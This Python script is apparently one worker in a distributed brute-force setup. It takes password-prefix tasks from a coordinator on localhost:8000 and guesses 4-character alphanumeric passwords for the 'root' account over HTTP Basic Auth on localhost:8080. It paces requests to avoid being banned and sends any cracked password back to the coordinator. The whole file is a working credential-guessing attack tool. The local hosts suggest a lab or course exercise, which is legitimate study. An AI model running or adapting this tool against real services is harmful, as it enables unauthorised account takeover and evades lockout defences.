import requests
from requests.auth import HTTPBasicAuth
import time
import string
import random
from itertools import product

COORDINATOR_URL = "http://localhost:8000"
REGISTER_ENDPOINT = f"{COORDINATOR_URL}/register"
TASK_ENDPOINT = f"{COORDINATOR_URL}/task"
RESULT_ENDPOINT = f"{COORDINATOR_URL}/result"

SLAVE_ID = f"slave-{random.randint(1000,9999)}"

def register_slave():
    try:
        response = requests.post(REGISTER_ENDPOINT, json={"slave_id": SLAVE_ID})
        print(f"[REGISTER] {response.status_code}: {response.text}")
    except Exception as e:
        print(f"[ERROR] Registration failed: {e}")

def fetch_task():
    try:
        response = requests.get(TASK_ENDPOINT, params={"slave_id": SLAVE_ID})
        if response.status_code == 204:
            return None
        return response.json()
    except Exception as e:
        print(f"[ERROR] Fetch task failed: {e}")
        return None

def submit_result(password):
    try:
        response = requests.post(RESULT_ENDPOINT, json={
            "slave_id": SLAVE_ID,
            "password": password
        })
        print(f"[RESULT] {response.status_code}: {response.text}")
    except Exception as e:
        print(f"[ERROR] Submit result failed: {e}")
        
def brute_force(prefix):
    charset = string.ascii_letters + string.digits
    for combo in product(charset, repeat=4):
        guess = ''.join(combo)
        if not guess.startswith(prefix):
            continue
        print(f"[TRYING] {guess}")
        try:
            r = requests.get("http://localhost:8080/", auth=HTTPBasicAuth("root", guess))
            if r.status_code == 200:
                print("[FOUND] Password correta:", guess)
                return guess
        except Exception as e:
            print("[ERROR] Falha ao contactar servidor alvo:", e)
        time.sleep(0.05)  # Evita banimento
    return None

def main():
    register_slave()
    while True:
        task = fetch_task()
        if task is None or "batch_prefix" not in task:
            print("[WAITING] No task available, retrying...")
            time.sleep(2)
            continue
        batch_prefix = task.get("batch_prefix")
        print(f"[TASK RECEIVED] Prefix: {batch_prefix}")
        result = brute_force(batch_prefix)
        if result:
            print(f"[SUCCESS] Password found: {result}")
            submit_result(result)
            break

if __name__ == "__main__":
    main()
